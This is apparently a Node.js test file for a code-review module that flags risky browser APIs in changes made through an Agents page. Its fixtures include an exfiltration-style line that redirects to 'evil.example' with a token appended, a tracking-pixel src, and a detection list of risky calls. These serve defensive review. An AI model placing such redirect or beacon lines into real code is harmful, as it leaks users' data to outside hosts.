// The Agents page's review flags (F2). agents.js is a browser module (DOM + auth.js), so this test
// loads only its pure "review rules" block, between the start/end markers.
import test from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";

const src = readFileSync(new URL("../../public/js/agents.js", import.meta.url), "utf8");
const start = src.indexOf("// ---------- review rules: start");
const end = src.indexOf("// ---------- review rules: end");
assert.ok(start > 0 && end > start, "review rules markers present in agents.js");
const block = src.slice(start, end);
assert.doesNotMatch(block, /\$\(|getElementById|querySelector|^\s*import\s/m, "the block stays pure (no DOM, no imports)");
const { reviewFlags, diffLines, RISKY } = await import("data:text/javascript;base64," + Buffer.from(block).toString("base64"));

const risks = (f) => f.filter((x) => x.level === "risk").map((x) => x.text).join("\n");
const infos = (f) => f.filter((x) => x.level === "info").map((x) => x.text).join("\n");

test("diffLines: LCS line diff", () => {
  assert.deepEqual(diffLines("a\nb\nc", "a\nx\nc"), [[" ", "a"], ["-", "b"], ["+", "x"], [" ", "c"]]);
  assert.deepEqual(diffLines("", "x"), [["-", ""], ["+", "x"]]);
});

test("new risky APIs are flagged when the change adds them", () => {
  const cases = {
    "navigator.sendBeacon": "navigator.sendBeacon('/x', d);",
    XMLHttpRequest: "const r = new XMLHttpRequest();",
    WebSocket: "new WebSocket('wss://x');",
    "serviceWorker.register": "navigator.serviceWorker.register('/sw2.js');",
    "location = / location.href =": "location.href = 'https://evil.example/' + t;",
    "fetch(": "fetch ('/api/x')",
    "<script": "<script src=\"/x.js\"></script>",
    eval: "eval(s)",
    "innerHTML / outerHTML / insertAdjacentHTML": "el.insertAdjacentHTML('beforeend', s)",
    "location.assign / location.replace": "window.location.replace(u)",
  };
  for (const [label, code] of Object.entries(cases)) {
    const f = reviewFlags("public/js/home.js", "const a = 1;\n", `const a = 1;\n${code}\n`);
    assert.match(risks(f), new RegExp(label.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")), label);
  }
  assert.equal(RISKY.length >= 14, true);
  // Comparisons are not assignments.
  assert.doesNotMatch(risks(reviewFlags("public/js/x.js", "a\n", "a\nif (location.href === u) go();\n")), /location =/);
});

test("risky code already in the file and untouched is a note, not a warning", () => {
  const old = "const r = await fetch('/api/fema');\nconst y = 1;\n";
  const f = reviewFlags("public/js/home.js", old, old.replace("y = 1", "y = 2"));
  assert.doesNotMatch(risks(f), /fetch\(/);
  assert.match(infos(f), /Already in the file, unchanged: fetch\(/);
  // Moving or rewriting the line that holds it counts as adding it.
  const g = reviewFlags("public/js/home.js", old, "const r = await fetch('/api/fema?x=1');\nconst y = 1;\n");
  assert.match(risks(g), /fetch\(/);
});

test("every new .js file and every changed line with <script or src= is flagged", () => {
  assert.match(risks(reviewFlags("public/js/helper.js", null, "export const x = 1;")), /New script file/);
  assert.match(risks(reviewFlags("public/js/helper.mjs", null, "export const x = 1;")), /New script file/);
  assert.doesNotMatch(risks(reviewFlags("public/new.html", null, "<p>hi</p>")), /New script file/);
  assert.doesNotMatch(risks(reviewFlags("public/js/home.js", "a", "b")), /New script file/);
  const page = "<head>\n<title>x</title>\n</head>";
  const f = reviewFlags("public/index.html", page, page.replace("</head>", "<script type=\"module\" src=\"/js/x.js\"></script>\n<img src=\"https://t.example/p.gif\">\n</head>"));
  assert.match(risks(f), /2 changed lines load a script or set src=/);
  assert.match(risks(f), /t\.example/);
  assert.doesNotMatch(risks(reviewFlags("public/index.html", page + "\n<img src=\"/a.png\">", page + "\n<img src=\"/a.png\">\n<p>x</p>")), /set src=/);
});

test("localStorage is informational; knowledge changes are flagged", () => {
  const f = reviewFlags("public/js/log.js", "a", "a\nlocalStorage.getItem('k')");
  assert.doesNotMatch(risks(f), /localStorage/);
  assert.match(infos(f), /Uses localStorage.*login session/);
  assert.match(risks(reviewFlags("knowledge/qa-engineer/x.md", "a", "b")), /knowledge file/);
});
